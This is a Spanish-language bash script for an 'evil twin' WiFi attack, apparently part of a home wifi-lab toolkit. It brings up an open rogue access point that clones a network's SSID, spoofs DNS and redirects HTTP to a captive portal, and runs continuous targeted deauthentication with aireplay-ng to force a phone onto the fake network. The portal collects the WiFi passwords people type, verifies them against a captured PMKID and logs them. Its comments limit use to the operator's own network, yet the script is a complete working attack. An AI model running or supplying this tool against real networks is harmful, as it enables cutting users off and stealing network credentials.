#!/usr/bin/env bash
# =============================================================================
#  02-evil-twin.sh — Gemelo malvado (AP falso + portal + deauth dirigido)
# =============================================================================
#  Qué hace, paso a paso:
#    1. La Intel (IF_AP) levanta un AP ABIERTO con el nombre de tu red (SSID).
#    2. dnsmasq da IP (DHCP) y resuelve TODOS los dominios al portal (DNS spoof).
#    3. Un portal web pide la "contraseña WiFi" y la VERIFICA contra el PMKID
#       real que capturaste con el script 01 (aircrack-ng, al instante).
#    4. La TP-Link (IF_ATACA) echa a tu móvil (CLIENTE) del router real con
#       deauth DIRIGIDO -> tu móvil ve el AP falso y entra al portal.
#
#  ⚠️  Te quedas sin WiFi: controla el equipo antena por CABLE de red.
#  ⚠️  Solo tu red y tu móvil. Ctrl+C para parar y limpiar todo.
#
#  Uso:   sudo bash 02-evil-twin.sh
# =============================================================================
DIR="$(cd "$(dirname "$0")" && pwd)"; source "$DIR/lib.sh"; need_root "$@"

# -- 0. Validación: necesitamos un handshake/PMKID real de tu red para poder
#       comprobar si la clave que escriban en el portal es la correcta.
#       Si no hay ninguna captura, la hacemos ahora (deauth + handshake).
if ! ls "$CAP_DIR"/*.hc22000 >/dev/null 2>&1; then
  warn "No hay captura para validar claves. Capturando handshake primero…"
  bash "$DIR/03-handshake.sh" 6 || true
fi
if ls "$CAP_DIR"/*.hc22000 >/dev/null 2>&1; then
  ok "Validación lista: el portal comparará las claves contra tu handshake/PMKID real."
else
  warn "Sin captura: el portal SOLO guardará las claves, sin poder decir si son correctas."
fi

PIDS=(); TMP=$(mktemp -d)
limpiar(){ echo; warn "Limpiando…"
  for p in "${PIDS[@]}"; do kill "$p" 2>/dev/null; done
  pkill -f "hostapd $TMP" 2>/dev/null; pkill -f "dnsmasq.*$TMP" 2>/dev/null
  pkill -f "wifi-lab/portal/server.py" 2>/dev/null; pkill -f "aireplay-ng --deauth" 2>/dev/null
  iptables -t nat -F 2>/dev/null
  ip addr flush dev "$IF_AP" 2>/dev/null
  nmcli dev set "$IF_AP" managed yes 2>/dev/null
  monitor_off "$IF_ATACA"; rm -rf "$TMP"
  ok "Listo. La Intel vuelve a ser WiFi normal."; exit 0; }
trap limpiar INT TERM

# -- 1. AP falso con hostapd ---------------------------------------------------
info "Preparando AP falso '$SSID' en la Intel ($IF_AP), canal $CANAL…"
nmcli dev set "$IF_AP" managed no 2>/dev/null
ip link set "$IF_AP" up; ip addr flush dev "$IF_AP"; ip addr add "$PORTAL_IP/24" dev "$IF_AP"
cat > "$TMP/hostapd.conf" <<H
interface=$IF_AP
driver=nl80211
ssid=$SSID
hw_mode=g
channel=$CANAL
auth_algs=1
wmm_enabled=0
H
hostapd "$TMP/hostapd.conf" >"$TMP/hostapd.log" 2>&1 & PIDS+=($!)
sleep 3
grep -q "AP-ENABLED" "$TMP/hostapd.log" && ok "AP falso levantado" || { err "hostapd falló:"; tail -5 "$TMP/hostapd.log"; limpiar; }

# -- 2. DHCP + DNS que apunta todo al portal ----------------------------------
info "Arrancando DHCP/DNS (dnsmasq)…"
cat > "$TMP/dnsmasq.conf" <<D
interface=$IF_AP
bind-interfaces
dhcp-range=$PORTAL_RANGO
dhcp-option=3,$PORTAL_IP
dhcp-option=6,$PORTAL_IP
address=/#/$PORTAL_IP
D
dnsmasq -C "$TMP/dnsmasq.conf" -d >"$TMP/dnsmasq.log" 2>&1 & PIDS+=($!)

# Redirige cualquier HTTP al portal (por si el navegador va por IP)
iptables -t nat -F
iptables -t nat -A PREROUTING -i "$IF_AP" -p tcp --dport 80 -j DNAT --to "$PORTAL_IP:80"

# -- 3. Portal cautivo ---------------------------------------------------------
info "Levantando portal en http://$PORTAL_IP …"
BSSID="$BSSID" SSID="$SSID" CAP_DIR="$CAP_DIR" python3 "$DIR/portal/server.py" & PIDS+=($!)
sleep 1

# -- 4. Deauth dirigido al móvil (con la TP-Link) ----------------------------
info "Echando a $CLIENTE del router real (deauth dirigido) con $IF_ATACA…"
monitor_on "$IF_ATACA" "$CANAL"
# aireplay-ng: deauth dirigido SOLO a la MAC del móvil (-c), de tu router (-a).
# --deauth 0 = continuo. Esto NO toca a otros dispositivos.
aireplay-ng --deauth 0 -a "$BSSID" -c "$CLIENTE" "$IF_ATACA" >"$TMP/deauth.log" 2>&1 & PIDS+=($!)

ok "TODO EN MARCHA. En tu móvil saldrá el portal '$SSID'."
ok "Escribe ahí tu clave: el portal te dirá si es correcta (la compara con el PMKID)."
echo "${B}---- claves que se vayan probando ----${N}"
touch "$DIR/portal/capturadas.log"; tail -f "$DIR/portal/capturadas.log" &
wait
